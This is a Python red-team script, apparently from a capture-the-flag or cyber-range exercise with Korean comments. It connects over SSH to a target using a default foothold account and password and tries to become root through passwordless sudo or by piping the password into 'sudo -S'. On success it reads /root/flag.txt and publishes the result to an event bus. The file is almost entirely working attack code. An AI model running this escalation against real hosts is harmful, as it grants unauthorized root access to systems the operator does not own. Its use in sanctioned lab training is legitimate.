"""Path P1 — sudo NOPASSWD 권한상승 (T1548.003).

ubuntu-arena에서 셸 획득 후 sudo -i로 root를 획득한다.
선행 조건: A/B/C 중 하나로 셸 확보.
"""

from __future__ import annotations

import os

import paramiko

from lib.event_bus import publish

TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")
USER = os.environ.get("FOOTHOLD_USER", "deploy")
PASSWORD = os.environ.get("FOOTHOLD_PASS", "password123")


def get_shell() -> paramiko.SSHClient | None:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(TARGET, port=22, username=USER, password=PASSWORD, timeout=5)
        return client
    except Exception as e:
        print(f"[red] SSH 접속 실패: {e}")
        return None


def try_sudo(client: paramiko.SSHClient) -> bool:
    _, stdout, stderr = client.exec_command("sudo -n id", timeout=5)
    output = stdout.read().decode()
    if "uid=0(root)" in output:
        return True
    _, stdout, _ = client.exec_command(f"echo '{PASSWORD}' | sudo -S id", timeout=5)
    output = stdout.read().decode()
    return "uid=0(root)" in output


if __name__ == "__main__":
    publish("red.attempt.started", {"attempt": "P1", "path": "privesc"})
    print("[red] Path P1 — sudo NOPASSWD 권한상승")

    client = get_shell()
    if not client:
        publish("red.done", {"summary": "셸 접속 실패"})
        raise SystemExit(0)

    if try_sudo(client):
        print("[red] sudo → root 성공")
        publish("red.foothold", {"host": "ubuntu-arena", "user": "root", "uid": 0, "path": "P1"})

        _, stdout, _ = client.exec_command("sudo cat /root/flag.txt", timeout=5)
        flag = stdout.read().decode().strip()
        if flag:
            print(f"[red] flag: {flag}")
            publish("red.objective", {"flag": flag})
    else:
        print("[red] sudo 실패 — 권한 제한됨")
        publish("red.stage.result", {"stage": "sudo_check", "ok": False})

    client.close()
    publish("red.done", {"summary": "sudo 권한상승 완료"})
